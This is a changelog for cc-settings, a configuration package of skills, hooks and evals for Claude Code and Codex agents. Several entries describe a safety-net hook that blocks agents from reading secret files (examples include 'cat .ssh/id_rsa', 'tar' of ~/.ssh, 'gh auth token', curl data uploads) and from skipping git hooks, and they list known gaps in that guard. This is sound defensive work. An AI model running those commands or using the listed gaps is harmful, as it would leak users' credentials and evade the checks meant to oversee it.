`/poke-holes` always runs at least the two-agent panel, however small the target, and ends with its Verdict line. On a 5-line file it used to read the code itself and skip the panel. `/fix` restores its stash with literal commands that find the tagged `stash@{n}`, apply it, then drop it. `/harvest` sends a mistake made by a tool call to a hook instead of the lint and test ladder, and ends by naming the files it wrote and asking whether to commit them.

Five eval cases changed how they grade. `dr-review-thread-fix-by-default` grades the plan, since its prompt says not to run commands. `share-learning-write-gate` accepts an offer to write a different note. The two `/harvest` cases accept checks written and tested in the working tree, with approval needed only to commit or edit shared standards. `poke-holes-adversarial-panel` adds a regex check for the Verdict line.

- src/scripts/eval-changed.ts
- src/scripts/eval-ablate.ts
- src/lib/lint-skills.ts
- skills/context-doc/SKILL.md
- skills/poke-holes/SKILL.md
- skills/fix/SKILL.md
- skills/harvest/SKILL.md
- evals/*/prompt.md
- evals/*/graders/
- evals/context-doc-glossary-question/

## [15.80.1] — 2026-10-20

`/autoresearch` no longer creates the `autoresearch/<skill>` branch before you confirm the config. Setup used to check out the branch in step 6 and ask for confirmation in step 8, so turning down the config still left a stray branch behind. The branch is now created only after you confirm. The same step also overwrote `results.tsv` before reading it to resume, which wiped a resumed run's history. It now writes the header only when the file doesn't exist yet. A resumed run continues from its last recorded round, and measures a new baseline only if its `results.tsv` has no data rows.

The `autoresearch-adds-held-out` eval was flaky because of the branch step, passing 1 of 3 on v15.79.2 and 2 of 3 on v15.80.0. Its LLM judge was also unreliable: Haiku, voting without reasoning, failed correct replies about half the time. The case now uses only deterministic graders. They check that no branch exists, that RESEARCH.md gained a held-out section that doesn't reword the test inputs, and that the reply asks for confirmation. The fixture is its own git repo, so the branch check reads that repo, not the suite's. The new skill passes 8 of 8 runs; v15.80.0 scores 0.75 in 6 of 6, below the 0.8 threshold, because every run creates the branch first. `autoresearch-confirm-before-loop` had the same Haiku judge and blocked a push on a correct reply, so it gets the same deterministic graders and passes 6 of 6.

- skills/autoresearch/SKILL.md
- evals/autoresearch-adds-held-out/
- evals/autoresearch-confirm-before-loop/

## [15.80.0] — 2026-10-20

Four ideas from Google Research's [harness2](https://github.com/google-research/harness2), a framework that edits an agent's prompts, skills, and hooks and measures the result. Its gains were measured on GLM-5 and Gemini 3.5 Flash, not Claude, so each change ships with an eval case instead of a claimed improvement.

- `/harvest` can now land a **hook** or a **script**. A mistake that is an agent command rather than code (running the full test suite, the wrong package manager) has no type or lint check to catch it; a `PreToolUse` deny whose reason names the right command does. Phase 4 also weighs context cost: on-demand artifacts first, and an always-on addition cuts an equal amount of always-on text.
- The harvest contract records a per-change verdict: helped, hurt, no observed effect, or confounded. A behavior that rests only on confounded changes is INCONCLUSIVE.
- `/autoresearch` ANALYZE targets the checklist item where samples of the same input disagree before one that fails consistently per input, which is more often a bad input or checklist item. Each hypothesis names the sample that motivated it.
- `/autoresearch` keeps a lessons file across runs at `~/.claude/tmp/autoresearch/LESSONS.md`: at most one entry per run, written only from a kept round whose held-out gain beat the noise floor, read at setup as hypotheses to try first.
- The RESEARCH.md template and checklist guidelines moved out of `/autoresearch` into `skills/autoresearch/RESEARCH-FORMAT.md`, read at setup, which keeps the skill under its line ceiling (now 484, down from 504). Claude manifest v26 and Codex manifest v22 install the new file.

**Files changed:**
- skills/harvest/SKILL.md, skills/harvest/CONTRACT.md, skills/autoresearch/SKILL.md, skills/autoresearch/RESEARCH-FORMAT.md
- src/lib/claude-managed-file-manifests.ts, src/lib/codex-runtime-manifests.ts, src/lib/lint-skills.ts, tests/install-e2e.test.ts
- evals/harvest-hook-for-tool-call/, evals/autoresearch-targets-split-samples/, evals/autoresearch-lesson-entry/
- CHANGELOG.md, package.json, plugin.json, .claude-plugin/plugin.json, src/setup.ts

## [15.79.2] — 2026-10-20

Two AGENTS.md rules, both from failures that kept repeating in real sessions. Shell Commands now warns that zsh does not split an unquoted `$VAR` into several arguments; that one quirk made a whole bisect run measure nothing and broke a commit's path list. Fail Loud now asks the agent to inspect every screenshot or capture it took before reporting done, after a render glitch shipped that was visible in the agent's own test captures. To stay under the 16 KB AGENTS.md ceiling, four nearby sentences are shorter (Post-Compaction Recovery, Clarify Before Full Work Mode, Plan Before Multi-File Changes, Functional DAG) with no rule removed.

**Files changed:**
- AGENTS.md
- CHANGELOG.md, package.json, plugin.json, .claude-plugin/plugin.json, src/setup.ts

## [15.79.1] — 2026-10-20

Sync with Claude Code v2.1.304. Codex v0.163.0 and the Codex app changelog have nothing new through 2026-10-20. One env var is now tracked, and three docs rows that had gone stale are corrected.

**Adopted:**
- `CLAUDE_CODE_AUTO_MODE_MODEL` (Claude Code 2.1.302) is in the env table and `knownEnvVars`. It picks the model for the client-side auto mode classifier. cc-settings does not set it.

**Docs:**
- `CLAUDE_CODE_FORK_SUBAGENT`: fork subagents are on by default on every surface, and `"0"` turns them off (2.1.302). The old row said `"1"` turned them on.
- `idleCompaction` can also be turned off from its new row in `/config` (2.1.302).
- `CLAUDE_CODE_AUTO_COMPACT_WINDOW` is in the env table and `knownEnvVars`, and the row notes the `k`/`M` suffixes it accepts (2.1.304).

**Files changed:**
- upstream/claude-code-manifest.json
- upstream/codex-manifest.json
- docs/settings-reference.md
- CHANGELOG.md, package.json, plugin.json, .claude-plugin/plugin.json, src/setup.ts

## [15.79.0] — 2026-10-19

Four skills and agents that repeated Claude Code's own features are gone or renamed. The `scaffolder` agent is merged into `implementer`, which already did the same boilerplate work. `/checkpoint` and its script are removed; use the built-in `/rewind` or a git commit. The `/explore` skill is removed; the `explore` agent it routed to stays. `/review` is renamed `/dr-review`, so typing `/review` now opens Claude Code's built-in `/code-review`. The managed library goes from 26 skills to 24, and re-running setup removes the old files from existing installs. The `/orchestrate` rollback step now reverts the bad commits instead of a soft reset, which left the failed phase's changes staged. Closes #223.

**Files changed:**
- agents/scaffolder.md, skills/checkpoint/, skills/explore/, src/scripts/checkpoint.ts, hooks/checkpoint.md (removed)
- skills/review/ → skills/dr-review/
- src/lib/claude-managed-file-manifests.ts (version 25), src/lib/codex-runtime-manifests.ts, src/lib/lint-skills.ts
- agents/implementer.md, skills/orchestrate/SKILL.md, docs and tests that named the removed items

## [15.78.0] — 2026-10-19

Each prompt and tool call now starts one hook process instead of several. A Bash call runs 3 hook processes instead of 4, an Edit 3 instead of 6, an Agent call 1 instead of 2, and a prompt 1 instead of 3. A new dispatcher reads the hook input once and runs that event's handlers in order inside one process. The secrets and destructive-command check runs first and still blocks the call if it crashes or times out; the advisory handlers fail open and are skipped if they throw or overrun. Handlers still run on their own when called directly, so tests, `hooks:bench` and the Codex plugin are unchanged. Async hooks, SessionStart and the install-docs check keep their own entries. Re-run setup so existing installs replace the per-script entries with the dispatcher. Part of #223.

**Files changed:**
- src/hooks/dispatch.ts (new), config/40-hooks.json
- src/lib/hook-runtime.ts, src/lib/settings-merge.ts, src/lib/claude-managed-file-manifests.ts
- src/hooks/*.ts handlers and src/scripts/post-edit.ts export `main(io)`
- src/scripts/hook-bench.ts, README.md, SECURITY.md, docs/hooks-reference.md, hooks/README.md
- tests/dispatch.test.ts (new), tests/hook-fail-open.test.ts, tests/settings-merge.test.ts, tests/install-e2e.test.ts, tests/codex-install.test.ts

## [15.77.0] — 2026-10-19

Fewer hooks run on every session: 29 hook commands on 16 events, down from 35 on 17. The four proof gates are gone: the typecheck before `git commit`, farolero, and the proof checks before `git push` and `gh pr create`. They ran one stack's `package.json` scripts, and each repo's own git hooks and CI now carry those checks (satus and novus already run them on every PR). The session-title hook and the CwdChanged hook are gone too; nothing read their output. The hook that blocks skipping a repo's git hooks stays. Bash logging, the swarm log, the ledger, the compaction handoff, failure tracking and desktop notifications stay, because a skill or another hook reads each of them. Re-run setup so existing installs drop the removed hooks. Part of #223.

**Files changed:**
- config/40-hooks.json, hooks/hooks.json
- src/hooks/pre-commit-farolero.ts, src/hooks/pre-pr-proof.ts, src/hooks/pre-push-proof.ts, src/scripts/pre-commit-tsc.ts, src/scripts/session-title.ts, src/scripts/cwd-changed.ts (deleted)
- src/lib/settings-merge.ts, src/lib/claude-managed-file-manifests.ts, src/lib/codex-runtime-manifests.ts, src/lib/install-source-inventory.ts, src/scripts/session-start.ts, src/scripts/hook-bench.ts
- README.md, hooks/README.md, docs/hooks-reference.md, docs/system-overview.md, docs/the-flow.md

## [15.76.0] — 2026-10-19

When a PR fixes a GitHub issue in a repo whose issues sync to Linear, `/ship` now finds the Linear copy the sync created and links that one, instead of filing a duplicate. It searches the mapped team by the GitHub issue's title and accepts a hit only when the Linear issue's attachment points at that GitHub issue. cc-settings now syncs its GitHub issues to the Open Source team.

**Files changed:**
- skills/ship/SKILL.md
- evals/ship-linear-synced-issue

## [15.75.0] — 2026-10-19

Claude can no longer read your secrets without asking. The safety-net hook blocks any Bash command that names `dotenvx` followed by `get`, `decrypt` or `keypair` before a `--`, and any command that names a secret `.env` file next to a file reader (`cat`, `grep`, `sed`, `paste`, `dd` and the rest), however many wrappers, flags or quoting tricks come first. Read denies cover `.env` files, editing `.claude/settings.json` or `settings.local.json` asks first, and `cp`/`mv` onto those files is denied. A few harmless commands now block too, such as `grep .env README.md` or `dotenvx set get value`; run them yourself with `!`. SECURITY.md lists what stays out of reach: variable and command substitution, globs, brace expansion, `bun -e` scripts, and `dotenvx run -- <a program that prints its environment>`.

Every hook command now runs with `--config="$HOME/.claude/src/bunfig.toml"`, a comment-only file, so a project's `bunfig.toml` `preload` cannot run code inside a hook. The hook audit trusts such a command only when both the script and that file match the install manifest. Re-run setup to rewrite the hook commands. Fixes #227.

**Files changed:**
- src/hooks/safety-net.ts, src/lib/hook-command.ts, src/lib/audit-hooks.ts, src/lib/hooks-fingerprint.ts, src/lib/settings-merge.ts, src/lib/platform.ts
- src/bunfig.toml, src/lib/claude-managed-file-manifests.ts, src/lib/codex-runtime-manifests.ts, src/lib/codex-plugin.ts, src/scripts/codex-hook.ts, src/scripts/session-start.ts
- config/10-core.json, config/30-permissions.json, config/40-hooks.json
- SECURITY.md, docs/settings-reference.md
- tests/safety-net.test.ts, tests/audit-hooks.test.ts, tests/session-start-preload.test.ts, tests/settings-merge.test.ts, tests/install-e2e.test.ts, tests/codex-hook.test.ts, tests/codex-install.test.ts, tests/hook-fail-open.test.ts

## [15.74.0] — 2026-10-19

Every session in a Darkroom repo now knows the repo's Linear team and project without anyone setting it up. The map lives in team-knowledge as `linear-map.json`, so one PR there updates it for the whole team. SessionStart caches it with `gh api` at most every 6 hours and prints `Linear: team DR, project "<name>"` for a mapped repo, or asks you to add an unmapped `darkroomengineering` repo by PR. `/ship` reads the shared map after your own `~/.claude/linear-teams.json` and puts the issue ID at the end of the PR title; `/build` starts the branch from the issue. Fixes #228.

**Files changed:**
- src/lib/knowledge-index.ts, src/lib/team-knowledge.ts, src/scripts/refresh-knowledge-index.ts, src/scripts/session-start.ts
- skills/ship/SKILL.md, skills/build/SKILL.md, docs/knowledge-system.md
- evals/ship-linear-issue, evals/ship-linear-shared-map, evals/build-linear-branch
- tests/linear-map.test.ts

## [15.73.0] — 2026-10-19

The shared React, style and performance rules now hold only advice that fits any React or CSS project. Next.js App Router, React Router, Tailwind and satus/novus specifics moved into the starters' own `.claude/rules/` files (satus#554, novus#36), so a Solid, Remix or plain-CSS project that touches a `.tsx` file no longer gets Server Component and `cn()` instructions. The React and performance rules also stop matching `app/**` and `components/**`. The three files go from 321 to 190 lines. Closes #222.

**Files changed:**
- rules/react.md, rules/style.md, rules/performance.md, profiles/nextjs.md

## [15.72.0] — 2026-10-19

The Codex bridge and the native Codex agents stop pinning a model. Each `codex-run.ts` call runs on the model Codex itself is configured to use, and each native agent runs on the session's model, so a Codex CLI upgrade brings newer models with no cc-settings release. `--model` and the `CODEX_EXEC_MODEL`, `CODEX_REVIEW_MODEL` and `CODEX_ASK_MODEL` env vars still pin a model for one call or one session. Re-run setup to regenerate the native agent files without their `model` lines.

**Files changed:**
- src/lib/codex.ts, src/scripts/codex-run.ts, src/lib/codex-install-state.ts, src/lib/codex-native-agents.ts
- docs/codex-bridge.md, docs/codex.md, docs/agent-models.md, docs/claude-vs-codex.md, skills/codex/SKILL.md, codex/AGENTS.append.md, CLAUDE-FULL.md
- tests/codex.test.ts, tests/codex-install.test.ts, tests/codex-run-model.test.ts

## [15.71.0] — 2026-10-19

TypeSafe stops sending from client repos by default. The install prompt now says what a TypeSafe key sends to api.typesafe.ai: prompts (delegation-detector), the task, edited file paths, command heads and answers (drift-fuse), and the conversation at compaction (fast-jev-compaction). Prompt scoring and drift scoring send nothing from a project until it sets `CC_TYPESAFE_PROJECT=1` in that project's `.claude/settings.json` `env`. fast-jev-compaction is upstream code that reads the key itself, so it is not covered by that switch yet; to keep a project off it, set `enabledPlugins` for `fast-jev-compaction@fast-jev-compaction` to `false` in that project's settings. drift-fuse is 0.1.1.

Plan files stop landing in your repos: cc-settings no longer sets `plansDirectory: ./plans`, and setup removes a leftover `./plans` value. context7 and chrome-devtools are pinned to `@upstash/context7-mcp@4.4.4` and `chrome-devtools-mcp@1.11.0`, and context7 drops `alwaysLoad`, so its tools defer behind tool search. `.tldrignore` is gone; `docs/tldr-cheatsheet.md` explains how to delete what llm-tldr left in projects. Fixes #220.

**Files changed:**
- src/lib/jev.ts, src/lib/claude-install-settings.ts, src/lib/settings-merge.ts, src/hooks/delegation-detector.ts
- plugins/drift-fuse/hooks/fuse.ts, plugins/drift-fuse/.claude-plugin/plugin.json
- config/10-core.json, config/20-mcp.json, .claude-plugin/plugin.json, .tldrignore (removed)
- docs/hooks-reference.md, docs/install.md, docs/settings-reference.md, docs/tldr-cheatsheet.md, hooks/README.md
- tests/typesafe-optin.test.ts, tests/delegation-detector.test.ts, tests/drift-fuse.test.ts, tests/mcp.test.ts, tests/settings-merge.test.ts
- src/setup.ts, package.json, plugin.json

## [15.70.0] — 2026-10-19

The four agents that edit code (implementer, tester, deslopper, scaffolder) now run on the model that spawned them instead of being locked to Sonnet, so picking Opus or Fable for a session carries through to the work. Read-only agents such as explore and reviewer stay on Sonnet. In standalone Codex these four agents follow the Codex session model. The git rules file loads only on git-related files (`.git`, `.gitignore`, `.github`), not on every file read; `/ship`, `/review` and `/cc` read it directly before committing. The rules index moved from `rules/README.md` to `docs/rules.md`. It was never installed, so installs are unaffected. Covers part of #222 and #223.

**Files changed:**
- agents/implementer.md, agents/tester.md, agents/deslopper.md, agents/scaffolder.md
- rules/git.md, rules/README.md → docs/rules.md, skills/ship/SKILL.md, skills/review/SKILL.md, skills/cc/SKILL.md
- CLAUDE-FULL.md, README.md, docs/README.md, docs/agent-models.md, docs/claude-vs-codex.md, docs/codex-bridge.md, docs/frontmatter-reference.md
- tests/agent-schema.test.ts, tests/codex-install.test.ts, tests/install-e2e.test.ts, tests/whats-on.test.ts

## [15.69.2] — 2026-10-19

Two older CHANGELOG entries (15.66.1 and 15.42.5) carried a leftover merge-conflict line, which showed on GitHub and tripped anything that parses the changelog. Both lines are gone. A new test scans every tracked text file for conflict markers and fails with the file and line, so a half-resolved merge cannot land again. Fixes #234.

**Files changed:**
- CHANGELOG.md, tests/no-conflict-markers.test.ts
- src/setup.ts, package.json, plugin.json, .claude-plugin/plugin.json

## [15.69.1] — 2026-10-19

`/ship` now files the Linear issue it creates into the repo's Linear project, not just its team. `~/.claude/linear-teams.json` takes an optional `project` per repo, and when a repo has no mapping yet, `/ship` asks for the project right after the team.

**Files changed:**
- skills/ship/SKILL.md, evals/ship-linear-issue/prompt.md, evals/ship-linear-issue/graders/criteria.md
- src/setup.ts, package.json, plugin.json, .claude-plugin/plugin.json

## [15.69.0] — 2026-10-19

Agents building a bot, assistant, or autonomous job inside a product now have a standard to work from. The new `profiles/durable-agents.md` covers what has to survive a crash or restart: which tools may rerun, how webhook and cron triggers avoid duplicate runs, why approvals and waits live in storage, and why agent PRs never auto-merge on client repos. Pi Durable is the reference implementation, with its API notes pinned to 1.3.0 and kept apart from the runtime-independent rules. `/build` points to the profile in Claude Code. Full installs only; light installs and Codex get no profiles. The Claude managed-files manifest moves to version 21, and version 20 is now pinned by hash. The README profile list names durable agents in place of the orchestration profile that version 19 removed.

**Files changed:**
- profiles/durable-agents.md, docs/profiles.md, skills/build/SKILL.md, README.md
- src/lib/claude-managed-file-manifests.ts, tests/codex-install.test.ts, tests/install-e2e.test.ts
- src/setup.ts, package.json, plugin.json

## [15.68.0] — 2026-10-19

GitHub Copilot CLI now follows the Darkroom standards in every repo, not only in repos set up with `project-init.ts`. When `~/.copilot` exists (or `COPILOT_HOME` is set), setup writes `AGENTS.md` into Copilot's personal instructions file, `copilot-instructions.md`, between `cc-settings:copilot` markers, plus a short note that Claude Code-only references don't apply there. Anything the user wrote in that file outside the markers stays as it is. Rollback and uninstall re-sync the block from the restored `~/.claude/AGENTS.md`, or remove it when that file is gone. A machine without Copilot CLI gets no `~/.copilot` directory. A malformed marker pair is reported and the file is left untouched; it never fails the install.

The new module ships under Claude managed-file manifest v20 and Codex runtime manifest v18. The Codex instruction-block helpers now take their markers as a parameter, so both hosts share them.

**Files changed:**
- src/lib/copilot-instructions.ts, tests/copilot-instructions.test.ts
- src/lib/codex-native-agents.ts, src/setup.ts
- src/lib/install-source-inventory.ts, src/lib/claude-managed-file-manifests.ts, src/lib/codex-runtime-manifests.ts
- tests/codex-install.test.ts, tests/install-e2e.test.ts

## [15.67.1] — 2026-10-16

The full Windows test suite on main is green again. Three real Windows bugs were behind its six failures:

- The safety net let `cd ~ && cat .ssh/id_rsa` and `tar czf keys.tgz -C ~ .ssh` through under Git Bash on Windows. It resolved both to backslash paths, which its home-directory secret patterns never matched. Resolved paths under home are now rewritten as `~/...` first, and `tar -C` members are joined as shell paths.
- The safety net treated any `~` in a `cd` target as unresolvable, so a Windows short path like `C:/Users/RUNNER~1/...` lost track of the directory and blocked a `gh` write in an org checkout. Only a leading `~` is special now, as in bash.
- The Codex hook adapter refused its own checkout when reached through a short path: `realpathSync` keeps `RUNNER~1` while `import.meta.dir` uses the long name. It compares with `realpathSync.native` now.

One installer test expected all-backslash separators where the installer writes the template's forward-slash tail after the managed source path. The path is valid either way, so the test now spells it the way the installer writes it.

**Files changed:**
- src/hooks/safety-net.ts, tests/safety-net.test.ts
- src/scripts/codex-hook.ts, tests/codex-hook.test.ts
- tests/codex-install.test.ts

## [15.67.0] — 2026-10-16

Every PR opened through `/ship` now has a Linear issue, even when the work started before anyone filed one. If the branch, title, body, or commits name no real issue, `/ship` creates one in the repo's team, assigned to you, and adds `Fixes <ID>` to the PR body so Linear links the PR and closes the issue on merge. It asks once per repo which team to use and remembers the answer in `~/.claude/linear-teams.json`; answering "No Linear" turns it off for that repo. Without a connected Linear MCP server the step is skipped and reported, never blocking. `/build` and `/fix` offer to create the issue up front when they are already asking clarifying questions, so the branch can carry the ID from the first push.

**Files changed:**
- skills/ship/SKILL.md, skills/build/SKILL.md, skills/fix/SKILL.md
- evals/ship-linear-issue/
- package.json, plugin.json, .claude-plugin/plugin.json, src/setup.ts

## [15.66.2] — 2026-10-16

Claude Code stops printing about 45 "mixes * with the trailing :* prefix syntax" warnings at startup on installs that date back to older cc-settings versions. Those versions shipped deny rules such as `Bash(curl * --data:*)` and `Bash(cp ~/.ssh/*:*)`. Claude Code reads the `*` in them literally, so the rules never matched and the guards they were meant to provide did nothing. `config/` already ships the working forms, but the union merge kept the old strings as user extras on every upgrade. They join `RETIRED_PERMISSION_RULES`, so setup removes them from `deny`. A user's own rule with the same shape is left alone.

**Files changed:**
- src/lib/settings-merge.ts, tests/settings-merge.test.ts
- package.json, plugin.json, .claude-plugin/plugin.json, src/setup.ts

## [15.66.1] — 2026-10-16

Sync with Claude Code v2.1.301, Codex v0.163.0, and the Codex app changelog through 2026-10-16. Nothing to adopt beyond one tracked env var.

**Adopted:**
- `CLAUDE_CODE_RETRY_WATCHDOG_MAX_USAGE_LIMIT_WAIT_MS` (Claude Code 2.1.301) in the env table and `knownEnvVars`: it ends unattended retry mode when a usage-limit reset is far away, which matters for overnight runs. cc-settings does not set it.

**Docs:**
- `docs/hooks-reference.md` notes that hook `updatedInput` is validated like Claude's own input (2.1.300).

**Files changed:**
- upstream/claude-code-manifest.json
- upstream/codex-manifest.json
- docs/settings-reference.md
- docs/hooks-reference.md
- CHANGELOG.md, package.json, plugin.json, .claude-plugin/plugin.json, src/setup.ts

## [15.66.0] — 2026-10-16

The safety hooks block again. Ten hooks read their input from environment variables that Claude Code never sets, so safety-net, the proof gates, and the edit guards saw an empty command and allowed everything. They now read the JSON Claude Code sends on stdin, and safety-net closes four gaps in its rules (#219, #221).

**Fixed:**
- safety-net, freeze-guard, pre-edit-validate, pre-pr-proof, pre-push-proof, pre-commit-farolero, pre-commit-tsc, check-docs-before-install, post-edit, and post-edit-tsc read `tool_input` from stdin through `readToolInput` in `src/lib/hook-runtime.ts`. The `TOOL_INPUT*` env vars stay as a fallback for the Codex shim. Tests and `hooks:bench` feed stdin the way Claude Code does, and `docs/hooks-reference.md` describes the real contract (#219).
- Every hook and the statusline run as `bun --no-env-file`, so a project's `.env` can no longer change hook settings such as the allowed gh account or the state directory. Re-run `setup.sh` to pick this up.
- safety-net reads commands with a quote-aware parser, so flags after a quoted message or heredoc are checked, a commit message that mentions a flag is not mistaken for it, and commands inside `( )`, loops, `if` blocks, `$( )`, `xargs`, and after `export` or `cd` are analyzed.
- safety-net blocks commands that print or copy secret files (`~/.ssh`, `~/.aws`, `~/.netrc`, `~/.gnupg`, `~/.git-credentials`, `~/.npmrc`, `~/.docker/config.json`, `~/.kube/config`, `gh/hosts.yml`, `.env` and `.envrc` files other than the example templates) with any reader, plus `gh auth token`. Using the files (`ssh -i`, `ssh-add`, `chmod`, `ls`, `sed -i`) stays allowed (#221).
- safety-net blocks `gh pr`, `gh issue`, `gh release`, `gh repo edit`, and `gh api` writes (including GraphQL mutations) to repos outside darkroomengineering and your own account, which was only a rule in the `triage` skill. The owner comes from `-R`, `GH_REPO`, a URL argument, the `repos/` path, or the repo's remotes; your login comes from `gh api user`; an unknown owner is blocked (#221).
- safety-net blocks skipping git hooks on commit, push, and merge: `--no-verify` and its prefixes, `commit -n`, `HUSKY`/`LEFTHOOK` set to `0` or `false`, `SKIP*` prefixes, and setting `core.hooksPath` through `-c`, `--config-env`, `GIT_CONFIG_*`, or `git config`. `git push -n` stays allowed as a dry run (#221).
- safety-net exits 1 on an internal error instead of allowing the command, so its `onFailure: "block"` setting takes effect (#221).

## [15.65.0] — 2026-10-15

Skill bodies lose about 20 KB of text that restated AGENTS.md, CLAUDE-FULL.md, rules, or other skills, and the skills now agree with the one-Codex-review-per-PR policy.

**Fixed:**
- `proof-of-work`, `review`, and `refactor` each ran their own Codex review, so a refactor followed by `/ship` triggered three or four. They now defer to the single per-PR review that `/ship` runs.
- `review-batch` and `retro` called `bun run` scripts that exist only in this repo; they now call the installed scripts.
- `cc` committed with `git add -A` and opened PRs with `--fill`, against `rules/git.md`.
- `context-doc` asked one question at a time, against the AGENTS.md rule of rounds of up to four.
- `audit` Tests mode used the `T` finding prefix, which Full mode assigns to Threat-Model; it now uses `X`.
- Stale references: a `MANUAL.md` "All Skills" table that does not exist (now `docs/skills.md`), wrong CLAUDE-FULL heading names, a nonexistent `[Unreleased]` CHANGELOG convention, and `cc` listing one version site instead of four.

**Removed:**
- `max_rounds` from `autoresearch` and the research linter: the loop never read it.
- `handoff`'s per-model degradation table, tied to retired models.
- Echo intros, "Remember" footers, generic examples, duplicate templates, and dated history notes across the library.

## [15.64.0] — 2026-10-15

A consolidation pass over the prompt surface: duplicate rules, contradictions, dead hooks, and instructions that could not run are gone. Every session loads about 6 KB less (CLAUDE-FULL.md 13.1 → 9.1 KB, output style 4.1 → 2.0 KB); a `.tsx` session loads about 12 KB less from rules.

**Fixed:**
- Agents with a `tools:` allowlist receive no MCP tools, so every "use tldr" instruction in agent bodies was dead. Agents now list the `mcp__tldr__*` tools they are told to use. `LS`, which no longer exists, is gone from every list.
- `pre-edit-validate` no longer suggests Write for edits over 15 lines; that contradicted the Editing rule.
- `reviewer` (read-only) is no longer told to implement the elegant version; `deslopper` no longer reports gap-fills its own rules forbid.
- Stale references: skill links to deleted rules, a missing implementer heading, deslopper paths that do not exist, a plan file cited from `schedule.ts`.

**Removed:**
- The `stop-summary` and `stop-failure` hooks. Their plain stdout never reached the model; `DEPRECATED_COMMAND_PATTERNS` prunes them from existing installs. Rerun `setup.sh` to refresh the hooks fingerprint.
- `rules/react-perf.md` (merged into `performance.md`) and `rules/ui-skills.md` (split into `style.md` and `motion-physics.md`), plus textbook content in `typescript.md`, `security.md`, `react.md`, and `accessibility.md`.
- `profiles/maestro.md`; the five stack profiles are cut to studio-specific content (62 → 16 KB).
- Dated audit reports under `docs/audits/` and `docs/consolidation-audits/`. Code comments that cited their finding IDs keep the invariant inline.
- The "Self-Evolving Learnings" rule: it wrote memory files that only agents with native `memory:` frontmatter ever load.
- SessionStart lines the model gains nothing from (auto-memory pointer, codemap-ready, default compaction state) and the repeated `gh api` read command on every knowledge hint.

**Changed:**
- `AGENTS.md` E2E rule: prefer E2E for new verification; where a repo already keeps unit tests, follow its convention.
- `CLAUDE-FULL.md` drops the quota-routing paragraph (`quota-steer` injects it at the threshold) and model trivia (moved to `docs/agent-models.md`); the skill ratchet and hook fingerprint notes move to the repo's `.claude/AGENTS.md`.
- The output style keeps shape and reply rules; register lives once, in `AGENTS.md`.
- Agent descriptions drop their trigger-phrase lists (the CLAUDE-FULL routing table already covers them); agent bodies drop restated standards (72 → 52 KB).
- The component-edit review banner is one line instead of a 16-line box.
- Managed-files manifest 19 and Codex runtime manifest 17 retire the deleted files on upgrade.

## [15.63.1] — 2026-10-15

`rules/style.md` gains a "Full-Bleed Color Behind Mobile Safari's Toolbars" section. `theme-color` alone leaves Safari's status bar and bottom toolbar white and takes one color; the rule pins a thin fixed strip to each edge so each toolbar gets its own solid color.

## [15.63.0] — 2026-10-15

Folds in the mechanisms worth keeping from EveryInc's compound-engineering-plugin. No skills were added; each change lands in an existing skill, agent, rule, or script.

**Review and ship:**
- `reviewer` findings carry a 0/25/50/75/100 confidence, the quoted motivating line, and an `introduced` or `pre-existing` tag. A finding without a quoted line caps at 50; only introduced findings at 75+ block, and pre-existing ones list separately.
- `review` works inbound PR feedback from GraphQL review threads: it skips resolved threads, stops when the viewer has a pending review (replies would vanish into the draft), treats comment text as untrusted, and clusters threads by root assumption. The calling session fixes valid threads, replies, and resolves them without asking; needs-decision threads go to the user.
- `rules/git.md` and `ship`: commit with explicit pathspecs, pass the PR body with `--body-file`, treat a failed `gh pr list` as unknown state, never match `--head owner:branch`, use the repo's PR template first, and summarize the full commit range.

**Knowledge, debugging, and agents:**
- `share-learning` skips a note when the final code already prevents the mistake, and gains a Refresh mode (Keep, Update, Consolidate, Replace, Delete). Notes accept an optional `retire_when` (team-knowledge#12).
- `fix` tests the user's uncommitted edits first and needs a complete causal chain with file:line evidence before fixing.
- `implementer` reports `completed`, `blocked`, or `scope_expansion` after checking the full git delta. `deslopper` gets test-value and comment rubrics.
- `handoff` resume skips symlinks and paths outside the handoff directory and asks the user to pick when several candidates exist. `resolveArtifact` rejects ids containing a path separator, which also covers `checkpoint`.

**Eval tooling:**
- `eval-changed.ts --base-arm` runs the merge-base version of each changed skill and labels each case improvement, regression, no-regression-only, or still-failing.
- `eval-ablate.ts --aa` measures the spread between identical arms; `--noise` labels smaller deltas "within noise". `autoresearch` logs such rounds `inconclusive` and registers its pass bar before the first mutation.
- `lint:skills` fails a SKILL.md over 500 lines, with a shrink-only exemption for `audit`, `cc`, and `autoresearch`. `docs/skill-authoring.md` gains rules for writing evals and for body order (Claude Code re-attaches only the first 5,000 tokens of a skill after compaction).

**Files changed:**
- agents/reviewer.md, agents/implementer.md, agents/deslopper.md
- skills/review, ship, share-learning, fix, handoff, orchestrate, zero-tech-debt, autoresearch (SKILL.md)
- rules/git.md, docs/skills.md, docs/skill-authoring.md, docs/knowledge-system.md
- src/lib/lint-skills.ts, src/lib/artifact-store.ts, src/schemas/knowledge.ts, schemas/knowledge.schema.json
- src/scripts/eval-changed.ts, src/scripts/eval-ablate.ts, src/scripts/handoff.ts
- tests/lint-skills.test.ts, tests/eval-scripts.test.ts, tests/handoff.test.ts, tests/lint-knowledge.test.ts, tests/skill-contracts.test.ts
- evals/: 7 new cases across review, ship, share-learning, fix, autoresearch. The ship commit and PR rules and the handoff stop-and-ask rule are pinned by `tests/skill-contracts.test.ts` instead: both skills run forked, so an eval case sees only the fork's report.
- src/setup.ts, package.json, plugin.json, .claude-plugin/plugin.json

## [15.62.1] — 2026-10-14

PR descriptions carry screenshots only when the change is visible. `rules/git.md` and the `/ship` PR template tell agents to link the Figma frame or Linear ticket a visual change implements and to leave a "Screenshots: before/after needed" line for the author, because `gh` cannot attach images. Refactor, logic, API, and tooling PRs get no screenshots. Adopts the team-knowledge convention `pr-screenshots-only-for-visual-changes`.

`lint:links` reads heading anchors with inline code kept, as GitHub does: ``### `idleCompaction` `` slugs to `idlecompaction`. It blanked inline code first, so any link to a backticked heading failed CI.

**Files changed:**
- rules/git.md, skills/ship/SKILL.md
- src/lib/lint-links.ts, tests/lint-links.test.ts
- src/setup.ts, package.json, plugin.json, .claude-plugin/plugin.json

## [15.62.0] — 2026-10-14

Sync with Claude Code v2.1.299 (2.1.297 and 2.1.298 were never published). Codex 0.162.1 and the Codex app changelog had no new entries.

**Adopted:**
- `idleCompaction` settings key (2.1.299): `src/schemas/settings.ts`, `docs/settings-reference.md`. The settings schema is strict, so setting the key to turn idle compaction off failed the parse. Idle compaction stays on: it compacts a 200K+ conversation left idle about 54 minutes before the one-hour cache expires, and only overlaps the compaction-trigger plugin past 200K, where it writes a summary instead of a verbatim compaction (`CLAUDE-FULL.md`).
